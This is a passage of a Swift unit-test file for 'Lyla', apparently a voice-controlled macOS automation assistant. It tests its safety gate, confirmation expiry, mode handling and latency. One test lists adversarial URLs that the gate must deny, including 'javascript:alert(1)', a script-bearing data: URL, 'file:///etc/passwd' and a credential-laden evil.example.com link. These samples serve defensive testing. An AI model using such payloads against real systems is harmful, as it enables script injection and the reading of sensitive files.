                "Expected excluded bundle: \(bundleID)"
            )
            cache.store(.init(
                pid: pid, appName: "Vault", bundleID: bundleID,
                windowTitle: "Secrets", focusedIsSecure: true, elements: elements, timestamp: t0
            ))
            XCTAssertNil(cache.cachedTree(for: pid, now: t0), "Password manager must never be cached: \(bundleID)")
        }

        // Stale target checks: app switch, window switch, coordinate drift, disabled, secure, live mismatch.
        let now: TimeInterval = 500
        let gate = LylaSafetyGate(selfPID: 999, clock: { now })
        let target = elements[4] // Export as PDF at (40, 200, 120, 28) -> mid=(100, 214)
        let snap = LylaControlSnapshot(
            appName: "Preview", bundleIdentifier: "com.apple.Preview", pid: 400,
            windowTitle: "Report.pdf", elements: [target]
        )

        // App PID switched.
        gate.armConfirmation(action: .clickIndex(5), reason: "Export", riskLevel: .medium, snapshot: snap, target: target)
        var otherApp = snap; otherApp.pid = 401
        XCTAssertEqual(gate.consumeVerifiedConfirmation(freshSnapshot: otherApp), .failure(.applicationChanged))

        // Target became disabled.
        gate.armConfirmation(action: .clickIndex(5), reason: "Export", riskLevel: .medium, snapshot: snap, target: target)
        var disabledSnap = snap; disabledSnap.elements[0].isEnabled = false
        XCTAssertEqual(gate.consumeVerifiedConfirmation(freshSnapshot: disabledSnap), .failure(.targetBecameSecure))

        // Focus shifted to a secure password field.
        gate.armConfirmation(action: .clickIndex(5), reason: "Export", riskLevel: .medium, snapshot: snap, target: target)
        var secureFocusSnap = snap; secureFocusSnap.focusedIsSecure = true
        XCTAssertEqual(gate.consumeVerifiedConfirmation(freshSnapshot: secureFocusSnap), .failure(.targetBecameSecure))

        // Live AX hit-test disagrees.
        gate.armConfirmation(action: .clickIndex(5), reason: "Export", riskLevel: .medium, snapshot: snap, target: target)
        XCTAssertEqual(
            gate.consumeVerifiedConfirmation(freshSnapshot: snap, liveTargetMatches: { _ in false }),
            .failure(.liveTargetMismatch)
        )

        // Coordinate drift > 24pt fails, while <= 24pt succeeds.
        gate.armConfirmation(action: .clickIndex(5), reason: "Export", riskLevel: .medium, snapshot: snap, target: target)
        var slightDrift = snap; slightDrift.elements[0].frame.x += 18
        XCTAssertEqual(
            gate.consumeVerifiedConfirmation(freshSnapshot: slightDrift, liveTargetMatches: { _ in true }),
            .success(.clickIndex(5))
        )
        gate.armConfirmation(action: .clickIndex(5), reason: "Export", riskLevel: .medium, snapshot: snap, target: target)
        var largeDrift = snap; largeDrift.elements[0].frame.y += 30
        XCTAssertEqual(gate.consumeVerifiedConfirmation(freshSnapshot: largeDrift), .failure(.targetMovedOrDisappeared))
    }

    // MARK: - Scenario Group C: SafetyGate Adversarial, URL Schemes, Ticket Lifecycle & Kill-Switch

    func testScenarioGroupC_SafetyGateAdversarialURLsTicketsAndKillSwitch() {
        var now: TimeInterval = 200
        let gate = LylaSafetyGate(selfPID: 777, clock: { now })
        gate.updateOverlayFrames([LylaScreenRect(x: 600, y: 10, width: 260, height: 54)])

        // 1. URL scheme allowlist vs adversarial schemes (including non-"://" bypass attempts!).
        let disallowedURLs = [
            "javascript:alert(1)",
            "javascript:123",
            "file:///etc/passwd",
            "file:/etc/passwd",
            "data:text/html,<script>alert(1)</script>",
            "ftp://files.example.com/secret",
            "customscheme://pwn",
            "https://user:pass@evil.example.com/login",
            "not-a-url",
        ]
        for bad in disallowedURLs {
            XCTAssertFalse(LylaMacOSBridge.isAllowedURL(bad), "URL must be disallowed: \(bad)")
            if case .deny = gate.evaluate(action: .openURL(bad), mode: .drive, snapshot: nil) {
                // expected
            } else {
                XCTFail("SafetyGate must hard-deny URL: \(bad)")
            }
        }
        if case .deny = gate.evaluate(action: .raycast("javascript://alert(1)"), mode: .drive, snapshot: nil) {
            // expected
        } else {
            XCTFail("SafetyGate must hard-deny non-raycast deeplink scheme")
        }

        let allowedURLs = [
            "https://example.com/docs",
            "http://localhost:8080/health",
            "raycast://confetti",
            "mailto:team@example.com",
            "x-apple.systempreferences:com.apple.preference.security",
            "shortcuts://run-shortcut?name=Morning",
        ]
        for good in allowedURLs {
            XCTAssertTrue(LylaMacOSBridge.isAllowedURL(good), "URL should be allowed: \(good)")
            XCTAssertEqual(gate.evaluate(action: .openURL(good), mode: .drive, snapshot: nil), .allow)
        }

        // 2. Risky label word-boundary precision (true positives confirm; innocent lookalikes do NOT).
        let snap = LylaControlSnapshot(
            appName: "Browser", bundleIdentifier: "com.apple.Safari", pid: 222,
            windowTitle: "Compose",
            elements: [
                LylaControlElement(index: 1, role: "AXButton", label: "Submit Order", frame: LylaScreenRect(x: 10, y: 10, width: 90, height: 28), source: .accessibility),
                LylaControlElement(index: 2, role: "AXButton", label: "View Postcard", frame: LylaScreenRect(x: 120, y: 10, width: 90, height: 28), source: .accessibility),
                LylaControlElement(index: 3, role: "AXButton", label: "Sender Info", frame: LylaScreenRect(x: 230, y: 10, width: 90, height: 28), source: .accessibility),
                LylaControlElement(index: 4, role: "AXButton", label: "Formatting Options", frame: LylaScreenRect(x: 340, y: 10, width: 120, height: 28), source: .accessibility),
            ]
        )
        if case .confirm(_, .high) = gate.evaluate(action: .clickIndex(1), mode: .drive, snapshot: snap) {
            // expected
        } else {
            XCTFail("Expected high-risk confirmation for Submit Order")
        }
        // Lookalike words ("Postcard", "Sender", "Formatting") must NOT false-trigger risky word check in .drive mode.
        XCTAssertEqual(gate.evaluate(action: .clickIndex(2), mode: .drive, snapshot: snap), .allow)
        XCTAssertEqual(gate.evaluate(action: .clickIndex(3), mode: .drive, snapshot: snap), .allow)
        XCTAssertEqual(gate.evaluate(action: .clickIndex(4), mode: .drive, snapshot: snap), .allow)

        // 3. Exact 10s expiry boundary: 9.9s succeeds, 10.0s expires.
        gate.armConfirmation(action: .press("cmd+q"), reason: "Quit", riskLevel: .high, snapshot: snap, target: nil)
        now += 9.9
        XCTAssertEqual(gate.consumeVerifiedConfirmation(freshSnapshot: snap), .success(.press("cmd+q")))
        // Replay fails immediately.
        XCTAssertEqual(gate.consumeVerifiedConfirmation(freshSnapshot: snap), .failure(.noPendingConfirmation))

        gate.armConfirmation(action: .press("cmd+q"), reason: "Quit", riskLevel: .high, snapshot: snap, target: nil)
        now += 10.0
        XCTAssertEqual(gate.consumeVerifiedConfirmation(freshSnapshot: snap), .failure(.expired))

        // 4. Three consecutive denials trigger pause signal.
        XCTAssertFalse(gate.recordDenial())
        XCTAssertFalse(gate.recordDenial())
        XCTAssertTrue(gate.recordDenial())

        // 5. Esc Esc detector: fast triggers, slow doesn't, and a 3rd Esc right after reset does NOT double-trigger!
        var esc = LylaEscDoubleTapDetector(windowSeconds: 0.45)
        XCTAssertFalse(esc.registerEscape(at: 1.00))
        XCTAssertFalse(esc.registerEscape(at: 1.50)) // 0.50s > 0.45s -> no trigger
        XCTAssertTrue(esc.registerEscape(at: 1.80))  // 0.30s <= 0.45s -> triggers & resets
        XCTAssertFalse(esc.registerEscape(at: 1.95)) // 3rd tap after reset must NOT double-trigger
        XCTAssertTrue(esc.registerEscape(at: 2.20))  // 4th tap within 0.25s of 3rd -> triggers cleanly
    }

    // MARK: - Scenario Group D: End-to-End Mode Matrix, Precedence & Latency Benchmarks

    func testScenarioGroupD_EngineModeMatrixMultiTurnAndLatencies() {
        let sendBtn = LylaControlElement(
            index: 1, role: "AXButton", label: "Send",
            frame: LylaScreenRect(x: 100, y: 100, width: 70, height: 28), source: .accessibility
        )
        let save1 = LylaControlElement(
            index: 2, role: "AXButton", label: "Save",
            frame: LylaScreenRect(x: 200, y: 100, width: 70, height: 28), source: .accessibility
        )
        let save2 = LylaControlElement(
            index: 3, role: "AXButton", label: "Save",
            frame: LylaScreenRect(x: 420, y: 100, width: 70, height: 28), source: .accessibility
        )
        let nextBtn = LylaControlElement(
            index: 4, role: "AXButton", label: "Next",
            frame: LylaScreenRect(x: 520, y: 100, width: 70, height: 28), source: .accessibility
        )
        var currentSnap = LylaControlSnapshot(
            appName: "Slack", bundleIdentifier: "com.tinyspeck.slackmacgap", pid: 500,
            windowTitle: "#launch", elements: [sendBtn, save1, save2, nextBtn]
        )

        var activeMode: LylaControlMode = .dryRun
        var executed: [LylaControlAction] = []
        let engine = LylaControlEngine(
            router: LylaControlRouter(),
            axCache: LylaAXLiveCache(),
            safetyGate: LylaSafetyGate(selfPID: 999),
            mode: { activeMode },
            sessionUnlocked: { true },
            snapshotProvider: { currentSnap },
            liveTargetVerifier: { _, _ in true },
            executor: { action, _, _ in
                executed.append(action)
                return .init(ok: true, message: "Executed \(action.dslLine)", usedBackgroundAX: true, dispatchMs: 0.2)
            }
        )

        // 1. Casual "go ahead" / "deny" when NO confirmation is pending must be ignored (nil), never hijack!
        XCTAssertNil(engine.handleUtterance("go ahead"))
        XCTAssertNil(engine.handleUtterance("deny"))
        XCTAssertTrue(executed.isEmpty)

        // 2. `.dryRun` simulates safely without ever calling executor or arming confirmation.
        activeMode = .dryRun
        let dryScroll = engine.handleUtterance("scroll down")
        XCTAssertEqual(dryScroll?.first?.ok, true)
        XCTAssertEqual(dryScroll?.first?.requiresConfirmation, false)
        XCTAssertTrue(dryScroll?.first?.message.contains("Dry run") == true)
        XCTAssertTrue(executed.isEmpty)

        let drySend = engine.handleUtterance("click Send")
        XCTAssertEqual(drySend?.first?.requiresConfirmation, true)
        XCTAssertFalse(engine.hasPendingConfirmation)
        XCTAssertTrue(executed.isEmpty)

        // 3. `.guide` is strictly read-only.
        activeMode = .guide
        let guideScroll = engine.handleUtterance("scroll down")
        XCTAssertEqual(guideScroll?.first?.ok, false)
        XCTAssertTrue(executed.isEmpty)

        // 4. `.review` requires confirmation even for safe scroll/tile; "deny" cancels cleanly.
        activeMode = .review
        let reviewTile = engine.handleUtterance("tile left")
        XCTAssertEqual(reviewTile?.first?.requiresConfirmation, true)
        XCTAssertTrue(engine.hasPendingConfirmation)
        XCTAssertTrue(executed.isEmpty)
        let denyTile = engine.handleUtterance("deny")
        XCTAssertEqual(denyTile?.first?.action, .denyPending)
        XCTAssertFalse(engine.hasPendingConfirmation)
        XCTAssertTrue(executed.isEmpty)

        // 5. `.assist` auto-runs safe scroll & tile, rejects ambiguous "Save", confirms "Next" & "Send".
        activeMode = .assist
        XCTAssertEqual(engine.handleUtterance("scroll down")?.first?.ok, true)
        XCTAssertEqual(engine.handleUtterance("tile left")?.first?.ok, true)
        XCTAssertEqual(executed.count, 2)

        let ambig = engine.handleUtterance("click Save")
        XCTAssertEqual(ambig?.first?.ok, false)
        XCTAssertTrue(ambig?.first?.message.contains("Ambiguous") == true)
        XCTAssertEqual(executed.count, 2)

        // Confirm Next -> executes; arm Send -> window switches -> confirm rejected!
        XCTAssertEqual(engine.handleUtterance("click Next")?.first?.requiresConfirmation, true)
        XCTAssertEqual(engine.handleUtterance("allow once")?.first?.ok, true)
        XCTAssertEqual(executed.last, .clickIndex(4, clicks: 1))

        XCTAssertEqual(engine.handleUtterance("click Send")?.first?.requiresConfirmation, true)
        currentSnap.windowTitle = "#exec-private"
        let driftedConfirm = engine.handleUtterance("allow once")
        XCTAssertEqual(driftedConfirm?.first?.ok, false)
        XCTAssertTrue(driftedConfirm?.first?.message.contains("Window changed") == true)
        XCTAssertEqual(executed.count, 3)

        // 6. `.drive` auto-clicks safe "Next", still confirms sensitive "Send", and honors "stop" mid-flow.
        activeMode = .drive
        currentSnap.windowTitle = "#launch"
        XCTAssertEqual(engine.handleUtterance("click Next")?.first?.ok, true)
        XCTAssertEqual(executed.count, 4)

        XCTAssertEqual(engine.handleUtterance("click Send")?.first?.requiresConfirmation, true)
        XCTAssertTrue(engine.hasPendingConfirmation)
        XCTAssertEqual(engine.handleUtterance("stop")?.first?.action, .stop)
        XCTAssertFalse(engine.hasPendingConfirmation)
        XCTAssertEqual(executed.count, 4)

        // 7. Built-in LYLA intent precedence check: "Hey Lyla, dictate scroll down" is captured by LylaIntent.
        XCTAssertEqual(LylaIntent.admitted("Hey Lyla, dictate scroll down", duringPlayback: false), .dictate("scroll down"))
        XCTAssertEqual(LylaIntent.admitted("Hey Lyla, stop", duringPlayback: false), .stop)
        XCTAssertEqual(LylaIntent.admitted("Hey Lyla, cancel", duringPlayback: false), .cancel)

        // 8. Latency benchmarks across 240 iterations (T0 router, T1 AX match, SafetyGate evaluate).
        let router = LylaControlRouter()
        let benchCommands = [
            "scroll down", "undo", "put Safari on the left half", "select all, then copy",
            "click the Export button", "run shortcut Daily", "raycast://confetti", "find",
        ]
        var t0Samples: [Double] = []
        var t1Samples: [Double] = []
        var sgSamples: [Double] = []
        t0Samples.reserveCapacity(240)
        t1Samples.reserveCapacity(240)
        sgSamples.reserveCapacity(240)
        let gate = LylaSafetyGate(selfPID: 999)

        for i in 0..<240 {
            let cmd = benchCommands[i % benchCommands.count]
            let s0 = CFAbsoluteTimeGetCurrent()
            let routed = router.route(cmd)
            t0Samples.append((CFAbsoluteTimeGetCurrent() - s0) * 1000.0)
            XCTAssertNotNil(routed)

            let s1 = CFAbsoluteTimeGetCurrent()
            _ = LylaAXReader.match(query: "Next", in: currentSnap.elements)
            t1Samples.append((CFAbsoluteTimeGetCurrent() - s1) * 1000.0)

            let s2 = CFAbsoluteTimeGetCurrent()
            _ = gate.evaluate(action: routed![0], mode: .assist, snapshot: currentSnap)
            sgSamples.append((CFAbsoluteTimeGetCurrent() - s2) * 1000.0)
        }

        func percentile(_ values: [Double], _ p: Double) -> Double {
            let sorted = values.sorted()
            let idx = min(sorted.count - 1, max(0, Int(Double(sorted.count - 1) * p)))
            return sorted[idx]
        }
        let t0Med = percentile(t0Samples, 0.50), t0P95 = percentile(t0Samples, 0.95)
        let t1Med = percentile(t1Samples, 0.50), t1P95 = percentile(t1Samples, 0.95)
        let sgMed = percentile(sgSamples, 0.50), sgP95 = percentile(sgSamples, 0.95)
        print(String(
            format: "LYLA_BENCH T0 median=%.4fms p95=%.4fms | T1 median=%.4fms p95=%.4fms | SafetyGate median=%.4fms p95=%.4fms",
            t0Med, t0P95, t1Med, t1P95, sgMed, sgP95
        ))
        XCTAssertLessThan(t0P95, 5.0, "T0 router p95 exceeded 5ms: \(t0P95)ms")
        XCTAssertLessThan(t1P95, 5.0, "T1 AX match p95 exceeded 5ms: \(t1P95)ms")
        XCTAssertLessThan(sgP95, 5.0, "SafetyGate p95 exceeded 5ms: \(sgP95)ms")
    }

    // MARK: - Scenario Group E: Non-Destructive Live macOS Smoke Test

    func testScenarioGroupE_LiveMacOSReadOnlySmokeTest() {
        let axTrusted = AXIsProcessTrusted()
        let screenRecording = CGPreflightScreenCaptureAccess()
        let unlocked = LylaFocus.unlocked
        let frontApp = NSWorkspace.shared.frontmostApplication
        let screenCount = NSScreen.screens.count

        // Read-only WindowManager frame computation on actual display bounds (never moves any window).
        let visibleRect = (NSScreen.main ?? NSScreen.screens.first).map {
            LylaScreenRect(x: $0.visibleFrame.origin.x, y: $0.visibleFrame.origin.y, width: $0.visibleFrame.width, height: $0.visibleFrame.height)
        } ?? LylaScreenRect(x: 0, y: 25, width: 1440, height: 875)
        let leftHalf = LylaWindowManager.computeFrame(visible: visibleRect, layout: .left, current: visibleRect)
        XCTAssertEqual(leftHalf.width, visibleRect.width / 2, accuracy: 0.5)
        XCTAssertEqual(leftHalf.height, visibleRect.height, accuracy: 0.5)

        // Read-only AXLiveCache snapshot (if Accessibility + unlocked session are available).
        let snap = LylaAXLiveCache.shared.snapshotFrontmost()

        // Read-only Accelerate frame diffing on a synthetic 2560x1440 Retina-like CGImage.
        let cs = CGColorSpaceCreateDeviceRGB()
        guard let ctx = CGContext(
            data: nil, width: 1280, height: 720, bitsPerComponent: 8, bytesPerRow: 1280 * 4,
            space: cs, bitmapInfo: CGImageAlphaInfo.premultipliedLast.rawValue
        ) else {
            return XCTFail("Failed to allocate test CGContext")
        }
        ctx.setFillColor(red: 0.12, green: 0.16, blue: 0.24, alpha: 1)
        ctx.fill(CGRect(x: 0, y: 0, width: 1280, height: 720))
        ctx.setFillColor(red: 0.9, green: 0.4, blue: 0.2, alpha: 1)
        ctx.fill(CGRect(x: 100, y: 100, width: 320, height: 180))
        guard let img1 = ctx.makeImage() else { return XCTFail("Failed to build img1") }

        let dStart = CFAbsoluteTimeGetCurrent()
        let diff1 = LylaFrameDiffer.analyze(image: img1, previousHash: nil, previousTiles: nil)
        let diffSame = LylaFrameDiffer.analyze(image: img1, previousHash: diff1.dHash, previousTiles: diff1.tileHashes)
        let diffMs = (CFAbsoluteTimeGetCurrent() - dStart) * 1000.0 / 2.0
        XCTAssertTrue(diffSame.unchanged, "Identical CGImages must report unchanged=true")
        XCTAssertEqual(diffSame.hammingDistance, 0)

        // Draw a distinct UI dialog/button change with inner border & label bars and verify tile diff catches it.
        ctx.setFillColor(red: 0.92, green: 0.95, blue: 0.98, alpha: 1)
        ctx.fill(CGRect(x: 680, y: 380, width: 220, height: 140))
        ctx.setFillColor(red: 0.1, green: 0.12, blue: 0.18, alpha: 1)
        ctx.fill(CGRect(x: 705, y: 420, width: 140, height: 18))
        ctx.fill(CGRect(x: 705, y: 455, width: 95, height: 18))
        guard let img2 = ctx.makeImage() else { return XCTFail("Failed to build img2") }
        let diffChanged = LylaFrameDiffer.analyze(image: img2, previousHash: diff1.dHash, previousTiles: diff1.tileHashes)
        XCTAssertFalse(diffChanged.unchanged)
        XCTAssertFalse(diffChanged.changedNormalizedRects.isEmpty)

        // Read-only Spotlight search check via sanitized env.
        let spotlightHits = LylaMacOSBridge.spotlightSearch(query: "Safari.app", limit: 3)

        print(String(
            format: "LYLA_LIVE_SMOKE axTrusted=%@ screenRecording=%@ unlocked=%@ screens=%d frontApp=%@ snapshotElements=%d frameDiffAvgMs=%.2f spotlightHits=%d",
            axTrusted ? "true" : "false",
            screenRecording ? "true" : "false",
            unlocked ? "true" : "false",
            screenCount,
            frontApp?.localizedName ?? "none",
            snap?.elements.count ?? -1,
            diffMs,
            spotlightHits.count
        ))
    }

    @MainActor
    func testCoordinatorPrecedenceAndOptInIsolation() async throws {
        final class MockField: LylaTarget, @unchecked Sendable {
            static func == (lhs: MockField, rhs: MockField) -> Bool { lhs === rhs }
            var value: String? = ""
            var inserted: [String] = []
            func editorValue() -> String? { value }
            func insert(_ body: String) -> Bool { inserted.append(body); value = body; return true }
            func sendButton() -> Int? { 1 }
            func press(_ button: Int) -> Bool { true }
            func visibleNarration() async -> String? { nil }
        }
        final class MockSpeaker: LylaPlayback {
            var playbackID: UInt64?
            func readPrivately(_ text: String) {}
            func stopReading() {}
        }

        let field = MockField()
        let speaker = MockSpeaker()
        var now: TimeInterval = 20
        var transcript: String?
        let coordinator = LylaCoordinator<MockField>(
            speaker: speaker,
            allowSend: true,
            focus: { field },
            transcribe: { _ in transcript.map { .init(text: $0) } },
            canRead: { true },
            notify: { _ in },
            clock: { now }
        )

        func speak(_ text: String) async {
            transcript = text
            let voice = [Float](repeating: 0.25, count: 1600)
            let quiet = [Float](repeating: 0, count: 1600)
            for _ in 0..<8 {
                now += 0.1
                coordinator.ingest(voice, speech: true, blocked: false, suppressed: false, captured: now)
            }
            for _ in 0..<8 {
                now += 0.1
                coordinator.ingest(quiet, speech: false, blocked: false, suppressed: false, captured: now)
            }
            await coordinator.operation?.value
            now += 1.2
        }

        // 1. Computer Control OFF (default nil handler): "scroll down" does not match or execute.
        await speak("scroll down")
        XCTAssertEqual(coordinator.diagnostics.last, .noMatch)

        // 2. Wire Computer Control engine ON.
        var executedControl: [LylaControlAction] = []
        let engine = LylaControlEngine(
            mode: { .assist },
            sessionUnlocked: { true },
            snapshotProvider: {
                LylaControlSnapshot(appName: "Safari", bundleIdentifier: "com.apple.Safari", pid: 400, windowTitle: "Docs")
            },
            executor: { action, _, _ in
                executedControl.append(action)
                return .init(ok: true, message: "OK", usedBackgroundAX: true, dispatchMs: 0.1)
            }
        )
        coordinator.handleComputerControl = { engine.handleUtterance($0) != nil }
        coordinator.onComputerControlReset = { engine.safetyGate.resetTask() }

        // 3. Built-in LYLA command ALWAYS wins ("Hey Lyla, dictate scroll down").
        await speak("Hey Lyla, dictate scroll down")
        XCTAssertEqual(field.inserted, ["scroll down"])
        XCTAssertTrue(executedControl.isEmpty, "Built-in dictate must win over computer control")
        // Pending send draft is active now -> computer control must NOT intercept while send is pending.
        await speak("scroll down")
        XCTAssertTrue(executedControl.isEmpty, "Computer control must not hijack while send draft is pending")
        coordinator.reset()
        now += 1.2

        // 4. Approved custom LYLA command ALWAYS wins over computer control.
        var customRan = 0
        let customHook = try LylaTrigger(phrase: "scroll down", action: .app, value: "Calendar").hook(id: "custom-scroll")
        coordinator.customCommands = { [customHook] }
        coordinator.runCommand = { _, _, _ in customRan += 1 }
        await speak("scroll down")
        XCTAssertEqual(customRan, 1, "Approved custom command must win over computer control")
        XCTAssertTrue(executedControl.isEmpty)

        // 5. Unclaimed safe computer-control command runs; ordinary prose is ignored.
        coordinator.customCommands = { [] }
        await speak("we should scroll through the feedback and copy the design team on Monday")
        XCTAssertTrue(executedControl.isEmpty)
        XCTAssertEqual(coordinator.diagnostics.last, .noMatch)

        await speak("scroll down")
        XCTAssertEqual(executedControl, [.scroll(direction: .down, amount: 6)])
        XCTAssertEqual(coordinator.diagnostics.last, .matched)
    }
}
